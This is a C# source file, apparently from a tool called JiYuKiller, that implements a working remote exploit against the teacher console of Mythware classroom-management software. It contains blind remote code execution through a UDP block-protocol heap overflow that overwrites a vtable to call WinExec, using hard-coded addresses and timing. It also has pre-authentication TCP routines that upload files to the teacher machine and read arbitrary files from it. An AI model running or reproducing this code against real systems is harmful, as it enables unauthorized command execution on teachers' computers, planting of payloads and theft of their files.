using System.Net.Sockets;
using System.Text;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.Core.JiYu;

/// <summary>
/// 教师机渗透引擎（MythwareTeacherVuln-2016 研究落地，纯远程盲打 RCE）。
/// 原理：UDP 块协议 CBlockRecverTransaction::ProcessBlock 只校验 index&lt;blocks，
/// 不校验 data_len 边界 → total_size=0x50 的小堆块被 0x78 字节 V 填充越界写，
/// 覆盖邻接事务的 vtable → 分发器按 GUID 命中事务后 call [H->vtable+0xc]，
/// 固定 vtable V=WinExec IAT−0xc（2016 无 ASLR/DEP，基址 0x400000），
/// 0x1c 触发帧 @0 的 1-4 字符命令即被盲执行（无回显，限 4 字符）。
/// 三阶段顺序（remote_batch_rce.py:163-190）：N 个 type=3 创建事务 →
/// N 个 type=1 V 填充溢出块 → N 个 0x1c 触发帧；GUID 三阶段复用。
/// </summary>
public class TeacherVulnEngine
{
    // ---- 版本参数（docs/protocol.md:77）----
    public const int Port2016 = 4705;
    public const int Port2021 = 4988;
    // 实测：实装 2.07.0.13488 的 TeacherMain.exe（6,308,640 B）导入表 lstrlenA=0x667310、WinExec=0x66731c，
    // 故 V=WinExec IAT−0xc=0x667310（+0 槽=无害 lstrlenA）。注意仓库里 7,080,448 B 的样本是另一构建，IAT 不同。
    public const uint VTable2016 = 0x667310;
    public const uint VTable2021 = 0x6b8344;   // 2021 版对应固定值（未实测）

    // ---- remote_batch_rce.py / mythware_poc.py 常数 ----
    private const uint BlockMagic = 0x424C434B;     // wire "KCLB"
    private const uint BlockVersion = 0x00010000;
    private const uint BlockPktLen = 1440;          // 块包恒 1440 字节（'A' 填充）
    private const uint BlockLenField = 1412;        // @0x08 长度字段恒 1412（PoC 不随 data_len 变化）
    private const uint BTotal = 0x50;               // B 事务 total_size（remote_batch_rce.py:20）
    private const uint FillLen = 0x78;              // V 填充长度（H-B delta 0x58 调优值）
    private const int CreateIntervalMs = 12;        // PoC 0.012s
    private const int FillIntervalMs = 6;           // PoC 0.006s
    private const int TriggerIntervalMs = 4;        // PoC 0.004s
    private const int GapAfterCreateMs = 600;       // PoC 0.6s
    private const int GapAfterFillMs = 500;         // PoC 0.5s
    private const int GapAfterTriggerMs = 1500;     // PoC 1.5s

    public string TeacherIp { get; }

    /// <summary>目标版本：2016→UDP 4705 / vtable 0x667310；2021→UDP 4988 / 0x6b8344。</summary>
    public int TargetYear { get; set; } = 2016;

    public int Port => TargetYear == 2021 ? Port2021 : Port2016;
    public uint VTable => TargetYear == 2021 ? VTable2021 : VTable2016;

    public TeacherVulnEngine(string teacherIp) => TeacherIp = teacherIp;

    /// <summary>
    /// 批量盲打 RCE：对教师机 WinExec 执行 1-4 字符命令（如 calc/cmd/note/rce）。
    /// 每个事务 = 1 个 type=3 创建包 + 1 个 type=1 V 填充溢出块 + 1 个 0x1c 触发帧（同一 GUID）。
    /// transactions=盲打次数（PoC 默认 150；实测 N=80 命中 32 / N=100 命中 14）。
    /// 盲打无回显：成功与否无法直接得知，返回发送统计行。
    /// progress(done,total)：done=已发数据报数，total=3×transactions。
    /// </summary>
    public async Task<string> BlindExecAsync(string command, int transactions, CancellationToken ct, Action<int, int>? progress = null)
    {
        if (TargetYear is not 2016 and not 2021)
            throw new ArgumentException($"TargetYear 仅支持 2016/2021，当前 {TargetYear}", nameof(TargetYear));
        if (transactions < 1)
            throw new ArgumentOutOfRangeException(nameof(transactions), "事务数必须 ≥ 1");
        if (Encoding.ASCII.GetByteCount(command) is < 1 or > 4)
            throw new ArgumentException("command 必须为 1-4 个 ASCII 字符（WinExec 命令名，不含扩展名）", nameof(command));

        int total = transactions * 3, sent = 0;
        void Step() { sent++; progress?.Invoke(sent, total); }

        // 阶段 1：N 个 type=3 创建事务（total=0x50，随机 GUID），间隔 12ms —— remote_batch_rce.py:163-168
        var guids = new byte[transactions][];
        for (int i = 0; i < transactions; i++)
        {
            ct.ThrowIfCancellationRequested();
            var g = new byte[16];
            Random.Shared.NextBytes(g);
            guids[i] = g;
            JiYuPacket.SendUdp(BuildBlockPacket1440(g, 3, BTotal, 0, 0, Array.Empty<byte>()), TeacherIp, Port);
            Step();
            await Task.Delay(CreateIntervalMs, ct);
        }
        await Task.Delay(GapAfterCreateMs, ct);

        // 阶段 2：V 填充溢出块（type=1，index=0，data_len=0x78，全填 V）—— remote_batch_rce.py:172-177
        var fill = new byte[FillLen];
        for (int i = 0; i < FillLen; i += 4)
            BitConverter.GetBytes(VTable).CopyTo(fill, i);
        for (int i = 0; i < transactions; i++)
        {
            ct.ThrowIfCancellationRequested();
            JiYuPacket.SendUdp(BuildBlockPacket1440(guids[i], 1, BTotal, 0, FillLen, fill), TeacherIp, Port);
            Step();
            await Task.Delay(FillIntervalMs, ct);
        }
        await Task.Delay(GapAfterFillMs, ct);

        // 阶段 3：0x1c 触发帧（命令+版本+GUID）→ call [vtable+0xc]=WinExec —— remote_batch_rce.py:187-190
        for (int i = 0; i < transactions; i++)
        {
            ct.ThrowIfCancellationRequested();
            JiYuPacket.SendUdp(JiYuPacket.BuildBlockTrigger(command, guids[i]), TeacherIp, Port);
            Step();
            await Task.Delay(TriggerIntervalMs, ct);
        }
        await Task.Delay(GapAfterTriggerMs, ct);

        return $"[*] n={transactions} target={TeacherIp}:{Port} year={TargetYear} vtable=0x{VTable:X8} command={command} " +
               $"| sent={sent} (create={transactions} + fill={transactions} + trigger={transactions}) " +
               $"| 盲打无回显，命中情况需在教师端确认";
    }

    /// <summary>
    /// 复刻 mythware_poc.build_packet（:27-53）：1440 字节块包，'A' 填充，
    /// @0x08 恒 1412；@0x24 教师本机 IP 4 字节（点分网络序）。
    /// 不用 JiYuPacket.BuildBlockPacket：后者按实际长度组包、长度字段随 data_len 变化，与 PoC 不一致。
    /// </summary>
    private byte[] BuildBlockPacket1440(byte[] guid, uint type, uint totalSize, uint index, uint dataLen, byte[] data)
    {
        var pkt = new byte[BlockPktLen];
        Array.Fill(pkt, (byte)'A');
        WriteU32(pkt, 0x00, BlockMagic);
        WriteU32(pkt, 0x04, BlockVersion);
        WriteU32(pkt, 0x08, BlockLenField);
        guid.CopyTo(pkt, 0x0C);
        WriteU32(pkt, 0x1C, type);                    // 1=数据块 / 3=只创建事务
        WriteU32(pkt, 0x20, 0);                       // 保留，PoC/protocol.md 固定 0（不能留 'A'）
        JiYuPacket.IpBytes(TeacherIp).CopyTo(pkt, 0x24);  // 教师本机 IP（点分 4 字节）
        WriteU32(pkt, 0x28, 0);                       // 保留，PoC/protocol.md 固定 0
        WriteU32(pkt, 0x2C, totalSize);
        WriteU32(pkt, 0x30, index);
        WriteU32(pkt, 0x34, 0);                       // seq 恒 0
        WriteU32(pkt, 0x38, dataLen);                 // 溢出点：接收端不校验 data_len ≤ 0x400
        if (dataLen > 0) data[..(int)dataLen].CopyTo(pkt, 0x3C);
        return pkt;
    }

    private static void WriteU32(byte[] buf, int off, uint v) => BitConverter.GetBytes(v).CopyTo(buf, off);
}

/// <summary>
/// TCP 4806 预认证文件操作（media_upload.py / media_read.py 落地）。
/// 12 字节帧头：flags=0、magic、payload_len（与 JiYuPacket.Build4806Frame 一致，直接复用）。
/// 写完后 Linger(1,0) RST 断开，避免响应路径崩溃 TeacherMain。
/// 注意：上传后教师端必崩溃一次；延迟 ≥250ms 否则只写壳；同名文件不截断。
/// </summary>
public static class MediaFs
{
    public const int PortMedia = 4806;

    private const uint MagicBrow = 0x42524F57;    // "BROW"：建立上传处理器（空 payload）
    private const uint MagicCreate = 0x55504649;  // wire 'I','F','P','U'：CREATE 文件事务
    private const uint MagicWrite = 0x55504642;   // wire 'B','F','P','U'：WRITE 数据
    private const uint MagicOpen = 0x4F50454E;    // "OPEN"：预认证读任意文件
    private const uint MagicRter = 0x52455452;    // wire 'R','T','E','R'：OPEN 响应头
    private const uint MagicData = 0x44415441;    // "ATAD"：DATA 块头
    private const uint UploadUid = 0x22334455;    // CREATE/WRITE 事务 ID（PoC 固定值，media_upload.py:34）
    private const int MaxDownload = 256 * 1024 * 1024;

    /// <summary>
    /// 预认证上传：BROW(空) → 30ms → CREATE(uid+偏移+UTF-16LE 路径+NUL) → 50ms →
    /// WRITE(uid+0+整个文件数据，PoC 单帧整写) → 延迟 delayMs → Linger(1,0) RST 断开。
    /// remotePath 相对教师进程 CWD 解析；供 WinExec 链使用须落在教师机 PATH 内
    /// （README.md:8 推荐 C:\Users\&lt;用户名&gt;\AppData\Local\Microsoft\WindowsApps）。
    /// </summary>
    public static async Task<(bool ok, string err)> UploadAsync(string teacherIp, string localFile, string remotePath, int delayMs = 250, CancellationToken ct = default)
    {
        try
        {
            byte[] fileData = await File.ReadAllBytesAsync(localFile, ct);
            using var client = new TcpClient();
            await client.ConnectAsync(teacherIp, PortMedia, ct);
            using var ns = client.GetStream();

            // media_upload.py:37-41：BROW → 0.03s → CREATE → 0.05s → WRITE
            await ns.WriteAsync(JiYuPacket.Build4806Frame(MagicBrow, Array.Empty<byte>()), ct);
            await Task.Delay(30, ct);

            // CREATE payload：<IIIIIIII uid,0,0,0,0,0,offset_lo,offset_hi> + UTF-16LE 路径 + NUL（media_upload.py:24-28）
            byte[] pathBytes = Encoding.Unicode.GetBytes(remotePath);
            var createPayload = new byte[32 + pathBytes.Length + 2];
            WriteU32(createPayload, 0, UploadUid);   // 其余 0（offset=0）
            pathBytes.CopyTo(createPayload, 32);
            await ns.WriteAsync(JiYuPacket.Build4806Frame(MagicCreate, createPayload), ct);
            await Task.Delay(50, ct);

            // WRITE payload：<II uid,0> + 文件数据（media_upload.py:41）
            var writePayload = new byte[8 + fileData.Length];
            WriteU32(writePayload, 0, UploadUid);
            fileData.CopyTo(writePayload, 8);
            await ns.WriteAsync(JiYuPacket.Build4806Frame(MagicWrite, writePayload), ct);
            await ns.FlushAsync(ct);

            // 写后延迟：README.md:7 建议 ≥250ms，否则只写壳（PoC 默认 5ms 仅 ~17KB）
            await Task.Delay(delayMs, ct);

            // Linger(1,0) → close 发 RST 防教师端响应路径崩溃（media_upload.py:44-46）
            client.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.Linger, new LingerOption(true, 0));
            client.Close();
            return (true, "");
        }
        catch (OperationCanceledException) { throw; }
        catch (Exception ex) { return (false, ex.Message); }
    }

    /// <summary>
    /// 预认证读任意文件：OPEN(payload=&lt;II offset_lo,offset_hi&gt;+UTF-16LE 路径+NUL) →
    /// 收 0x18 RTER 头(status+64 位大小) + 0x14 DATA 块头(magic ATAD/长度/偏移)分块重组。
    /// 整体 8s 截止、单次读 0.5s 软超时（照抄 media_read.read_file :33-82）。
    /// </summary>
    public static async Task<(bool ok, byte[]? data, string err)> DownloadAsync(string teacherIp, string remotePath, CancellationToken ct = default)
    {
        try
        {
            using var client = new TcpClient();
            await client.ConnectAsync(teacherIp, PortMedia, ct);
            using var ns = client.GetStream();

            // OPEN 帧（media_read.py open_msg :21-30）：flags=0 + magic + len=8+pw + <II 偏移 8B> + UTF-16LE 路径 + NUL
            byte[] pathBytes = Encoding.Unicode.GetBytes(remotePath);
            var openPayload = new byte[8 + pathBytes.Length + 2];
            pathBytes.CopyTo(openPayload, 8);
            await ns.WriteAsync(JiYuPacket.Build4806Frame(MagicOpen, openPayload), ct);
            await ns.FlushAsync(ct);

            using var buf = new MemoryStream();
            var deadline = DateTime.UtcNow + TimeSpan.FromSeconds(8);
            long? size = null;
            uint status = 0;
            while (DateTime.UtcNow < deadline && buf.Length < MaxDownload)
            {
                var chunk = new byte[65536];
                int n;
                using (var rcts = CancellationTokenSource.CreateLinkedTokenSource(ct))
                {
                    rcts.CancelAfter(500);
                    try { n = await ns.ReadAsync(chunk.AsMemory(), rcts.Token); }
                    catch (OperationCanceledException) when (!ct.IsCancellationRequested)
                    {
                        // 0.5s 无新数据：若已收满 size+0x14+0x18 则结束，否则继续等（media_read.py:45-47）
                        if (size.HasValue && buf.Length >= size.Value + 0x14 + 0x18) break;
                        continue;
                    }
                }
                if (n <= 0) break;
                buf.Write(chunk, 0, n);

                if (!size.HasValue && buf.Length >= 0x18)
                {
                    byte[] head = buf.GetBuffer();
                    uint magic = BitConverter.ToUInt32(head, 4);
                    if (magic != MagicRter)
                        return (false, null, $"unexpected first header 0x{magic:X8}");
                    status = BitConverter.ToUInt32(head, 0x0C);
                    size = (long)BitConverter.ToUInt64(head, 0x10);
                    if (size > MaxDownload) size = MaxDownload;
                    if (status != 0) break;
                }
            }

            byte[] raw = buf.ToArray();
            if (size is null)
                return (false, null, $"no RTER header ({raw.Length} bytes)");
            if (status != 0)
                return (false, null, $"RTER status={status} size={size}");

            // 剥 0x18 RTER 头，按 DATA 块重组（media_read.py:66-82）
            using var data = new MemoryStream();
            int off = 0x18;
            while (off + 0x14 <= raw.Length)
            {
                if (BitConverter.ToUInt32(raw, off + 4) != MagicData) break;
                int hlen = (int)BitConverter.ToUInt32(raw, off + 8);
                if (hlen < 8) break;
                int take = hlen - 8;
                if (off + 0x14 + take > raw.Length) take = raw.Length - (off + 0x14);
                data.Write(raw, off + 0x14, take);
                off += 0x14 + (hlen - 8);
                if (data.Length >= size) break;
            }

            byte[] result = data.ToArray();
            if (result.Length > size) result = result[..(int)size.Value];
            if (result.Length == 0)
                return (false, null, "status=0 但未收到 DATA 块");
            return (true, result, result.Length < size ? $"incomplete: got {result.Length}/{size}" : "");
        }
        catch (OperationCanceledException) { throw; }
        catch (Exception ex) { return (false, null, ex.Message); }
    }

    private static void WriteU32(byte[] buf, int off, uint v) => BitConverter.GetBytes(v).CopyTo(buf, off);
}
